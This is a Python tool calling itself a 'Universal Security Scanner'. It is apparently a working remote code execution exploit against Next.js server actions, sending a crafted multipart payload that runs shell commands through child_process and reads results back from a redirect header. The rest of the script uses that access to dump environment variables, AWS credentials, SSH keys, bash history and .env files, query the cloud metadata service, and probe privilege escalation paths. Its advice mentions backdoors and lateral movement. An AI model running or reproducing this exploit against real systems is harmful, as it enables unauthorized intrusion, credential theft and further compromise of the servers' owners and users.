#!/usr/bin/env python3
"""
Universal Security Scanner via RCE
Comprehensive enumeration and privilege escalation checker
"""

import asyncio
import sys
import json
import base64
import re
from urllib.parse import unquote
from datetime import datetime

if sys.platform == "win32":
    asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())

import aiohttp


class Colors:
    """ANSI color codes"""

    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    BOLD = "\033[1m"
    END = "\033[0m"


async def rce_execute(target, cmd, timeout=30):
    """Execute command via RCE"""

    cmd_b64 = base64.b64encode(cmd.encode()).decode()
    wrapped = f"echo {cmd_b64} | base64 -d | bash 2>&1 | base64 -w 0"

    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{wrapped}').toString().trim();"
        f";throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = json.dumps(
        {
            "then": "$1:__proto__:then",
            "status": "resolved_model",
            "reason": -1,
            "value": '{"then":"$B1337"}',
            "_response": {
                "_prefix": prefix,
                "_chunks": "$Q2",
                "_formData": {"get": "$1:constructor:constructor"},
            },
        }
    )

    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    body_parts = [
        boundary + "\r\n",
        'Content-Disposition: form-data; name="0"\r\n\r\n',
        part0 + "\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="1"\r\n\r\n',
        '"$@0"\r\n',
        boundary + "\r\n",
        'Content-Disposition: form-data; name="2"\r\n\r\n',
        "[]\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="3"\r\n\r\n',
        '{"\\""$$":{{}}\r\n',
        boundary + "--",
    ]
    body = "".join(body_parts)

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
        "Next-Action": "x",
    }

    client_timeout = aiohttp.ClientTimeout(total=timeout)
    connector = aiohttp.TCPConnector(force_close=True)

    try:
        async with aiohttp.ClientSession(
            timeout=client_timeout, connector=connector
        ) as session:
            async with session.post(
                target,
                data=body.encode("utf-8"),
                headers=headers,
                ssl=False,
                allow_redirects=False,
            ) as resp:
                redirect = resp.headers.get("x-action-redirect", "")

                if "?a=" in redirect:
                    match = re.search(r"\?a=([A-Za-z0-9+/=]+)", redirect)
                    if match:
                        b64_result = unquote(match.group(1))
                        try:
                            result = base64.b64decode(b64_result).decode(
                                "utf-8", errors="ignore"
                            )
                            return result.strip()
                        except:
                            return None
                return None
    except Exception as e:
        return f"ERROR: {str(e)}"


async def scan_system_info(target):
    """Basic system enumeration"""

    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[1] SYSTEM INFORMATION{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "OS Info": "cat /etc/os-release 2>/dev/null || uname -a",
        "Hostname": "hostname; echo ---; cat /etc/hostname 2>/dev/null",
        "User": "whoami; echo ---; id",
        "Kernel": "uname -r",
        "Architecture": "uname -m",
        "Uptime": "uptime",
        "Date/Time": "date",
        "Timezone": "cat /etc/timezone 2>/dev/null || date +%Z",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=10)
        if result and not result.startswith("ERROR"):
            results[name] = result
            print(
                f"{Colors.GREEN}✓{Colors.END} {name}: {result.split(chr(10))[0][:60]}"
            )
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results


async def scan_container_info(target):
    """Container/virtualization detection"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[2] CONTAINER & VIRTUALIZATION{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Container Type": "cat /proc/1/cgroup | head -3",
        "Docker": "test -f /.dockerenv && echo 'Docker container' || echo 'Not Docker'",
        "Kubernetes": "ls -la /var/run/secrets/kubernetes.io/ 2>&1",
        "Cloud Provider": "curl -s -m 2 http://169.254.169.254/latest/meta-data/instance-id 2>&1 || echo 'Not AWS EC2'",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=15)
        if result and not result.startswith("ERROR"):
            results[name] = result
            status = "DETECTED" if "Not" not in result[:50] else "Not found"
            color = Colors.YELLOW if status == "DETECTED" else Colors.GREEN
            print(f"{color}►{Colors.END} {name}: {status}")
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results


async def scan_network(target):
    """Network enumeration"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[3] NETWORK CONFIGURATION{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Interfaces": "ip addr 2>/dev/null || ifconfig -a 2>/dev/null || echo 'No network tools'",
        "Routes": "ip route 2>/dev/null || route -n 2>/dev/null",
        "DNS": "cat /etc/resolv.conf",
        "Hosts": "cat /etc/hosts | grep -v '^#' | grep -v '^$'",
        "Listening Ports": "netstat -tlnp 2>/dev/null || ss -tlnp 2>/dev/null",
        "Active Connections": "netstat -tnp 2>/dev/null | head -20",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=15)
        if result and not result.startswith("ERROR"):
            results[name] = result
            lines = len(result.split("\n"))
            print(f"{Colors.GREEN}✓{Colors.END} {name}: {lines} lines")
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results


async def scan_filesystem(target):
    """Filesystem enumeration"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[4] FILESYSTEM{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Mounts": r"mount | grep -v 'tmpfs\|proc\|sys'",
        "Disk Usage": "df -h",
        "Home Directories": "ls -la /home/ 2>/dev/null",
        "Current Directory": "pwd; echo ---; ls -la",
        "Writable Paths": r"find / -writable -type d 2>/dev/null | grep -v '/proc\|/sys' | head -20",
        "SUID Files": "find / -perm -4000 -type f 2>/dev/null | head -20",
        "World-Writable Files": "find / -perm -002 -type f 2>/dev/null | head -20",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=30)
        if result and not result.startswith("ERROR"):
            results[name] = result
            count = len([l for l in result.split("\n") if l.strip()])
            print(f"{Colors.GREEN}✓{Colors.END} {name}: {count} items")
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results


async def scan_credentials(target):
    """Search for credentials and secrets"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[5] CREDENTIALS & SECRETS{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Environment Variables": "env | sort",
        "AWS Credentials": "cat ~/.aws/credentials 2>/dev/null",
        "SSH Keys": "find /home -name 'id_*' -o -name 'authorized_keys' 2>/dev/null",
        "Bash History": "cat ~/.bash_history 2>/dev/null | tail -50",
        ".env Files": "find / -name '.env' -type f 2>/dev/null | head -10",
        "Config Files": "find /etc -name '*.conf' -type f 2>/dev/null | head -20",
        "Database Configs": "find / -name 'database.yml' -o -name 'db.conf' 2>/dev/null",
        "Password in Files": r"grep -r 'password\|passwd\|pwd' /etc 2>/dev/null | head -10",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=20)
        if result and not result.startswith("ERROR") and result.strip():
            results[name] = result
            sensitive = any(
                k in result.lower() for k in ["password", "secret", "key", "token"]
            )
            color = Colors.YELLOW if sensitive else Colors.GREEN
            print(
                f"{color}✓{Colors.END} {name}: {'FOUND!' if sensitive else 'Retrieved'}"
            )
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}: Not found")

    return results


async def scan_privesc(target):
    """Privilege escalation vectors"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[6] PRIVILEGE ESCALATION{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Sudo Rights": "sudo -l 2>&1",
        "Capabilities": "cat /proc/self/status | grep Cap",
        "Cron Jobs": "ls -la /etc/cron* 2>/dev/null; crontab -l 2>/dev/null",
        "Writable /etc/passwd": "test -w /etc/passwd && echo 'WRITABLE!' || echo 'Not writable'",
        "Writable /etc/shadow": "test -w /etc/shadow && echo 'WRITABLE!' || echo 'Not writable'",
        "Docker Socket": "ls -la /var/run/docker.sock 2>&1",
        "Kernel Exploits": "uname -r; echo ---; cat /proc/version",
    }

    results = {}
    vectors = []

    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=15)
        if result and not result.startswith("ERROR"):
            results[name] = result

            # Analyze for privilege escalation
            if "WRITABLE" in result:
                vectors.append(f"🔥 {name} - CRITICAL")
                print(f"{Colors.RED}🔥{Colors.END} {name}: EXPLOITABLE!")
            elif "docker.sock" in result and "srw" in result:
                vectors.append(f"🔥 Docker Socket - CRITICAL")
                print(f"{Colors.RED}🔥{Colors.END} {name}: EXPLOITABLE!")
            elif "NOPASSWD" in result:
                vectors.append(f"⚠️  Sudo without password")
                print(f"{Colors.YELLOW}⚠️ {Colors.END} {name}: Found sudo rights")
            else:
                print(f"{Colors.GREEN}✓{Colors.END} {name}: Checked")
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results, vectors


async def scan_processes(target):
    """Running processes"""

    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}[7] PROCESSES & SERVICES{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*80}{Colors.END}")
    print()

    checks = {
        "Process List": "ps aux | head -30",
        "Systemd Services": "systemctl list-units --type=service 2>/dev/null | head -20",
        "Running as Root": "ps aux | grep root | head -10",
    }

    results = {}
    for name, cmd in checks.items():
        result = await rce_execute(target, cmd, timeout=15)
        if result and not result.startswith("ERROR"):
            results[name] = result
            count = len(result.split("\n"))
            print(f"{Colors.GREEN}✓{Colors.END} {name}: {count} lines")
        else:
            print(f"{Colors.RED}✗{Colors.END} {name}")

    return results


async def generate_report(target, all_results, vectors):
    """Generate summary report"""

    print(f"\n{Colors.BOLD}{Colors.MAGENTA}{'='*80}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.MAGENTA}SECURITY ASSESSMENT SUMMARY{Colors.END}")
    print(f"{Colors.BOLD}{Colors.MAGENTA}{'='*80}{Colors.END}")
    print()

    print(f"{Colors.BOLD}Target:{Colors.END} {target}")
    print(
        f"{Colors.BOLD}Scan Time:{Colors.END} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
    )
    print()

    # Count findings
    total_checks = sum(len(r) for r in all_results.values())
    print(f"{Colors.BOLD}Total Checks:{Colors.END} {total_checks}")

    # Privilege escalation vectors
    if vectors:
        print(f"\n{Colors.RED}{Colors.BOLD}🚨 CRITICAL FINDINGS:{Colors.END}")
        for v in vectors:
            print(f"  • {v}")
    else:
        print(
            f"\n{Colors.GREEN}✓ No obvious privilege escalation vectors found{Colors.END}"
        )

    # Recommendations
    print(f"\n{Colors.BOLD}RECOMMENDATIONS:{Colors.END}")
    print("  1. Review all environment variables for sensitive data")
    print("  2. Check writable directories for backdoor opportunities")
    print("  3. Analyze network connections for lateral movement")
    print("  4. Enumerate cloud credentials for privilege escalation")
    print("  5. Search filesystem for additional secrets")

    print(f"\n{Colors.BOLD}{Colors.MAGENTA}{'='*80}{Colors.END}")


async def main():
    if len(sys.argv) < 2:
        print(f"{Colors.BOLD}Universal Security Scanner via RCE{Colors.END}")
        print()
        print("Usage: python universal_scanner.py <target>")
        print()
        print("Example:")
        print("  python universal_scanner.py https://target.example")
        print()
        print("Features:")
        print("  • System enumeration")
        print("  • Container detection")
        print("  • Network configuration")
        print("  • Filesystem analysis")
        print("  • Credential hunting")
        print("  • Privilege escalation checks")
        print("  • Process enumeration")
        sys.exit(1)

    target = sys.argv[1]

    print(f"{Colors.BOLD}{Colors.BLUE}")
    print("=" * 80)
    print("UNIVERSAL SECURITY SCANNER")
    print("=" * 80)
    print(f"{Colors.END}")
    print(f"Target: {target}")
    print(f"Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print()

    all_results = {}
    vectors = []

    # Run all scans
    all_results["system"] = await scan_system_info(target)
    all_results["container"] = await scan_container_info(target)
    all_results["network"] = await scan_network(target)
    all_results["filesystem"] = await scan_filesystem(target)
    all_results["credentials"] = await scan_credentials(target)
    privesc_results, privesc_vectors = await scan_privesc(target)
    all_results["privesc"] = privesc_results
    vectors.extend(privesc_vectors)
    all_results["processes"] = await scan_processes(target)

    # Generate report
    await generate_report(target, all_results, vectors)

    # Save detailed results
    output_file = "scan_results.json"
    with open(output_file, "w") as f:
        json.dump(all_results, f, indent=2)

    print(f"\n{Colors.GREEN}✓{Colors.END} Detailed results saved to: {output_file}")


if __name__ == "__main__":
    asyncio.run(main())
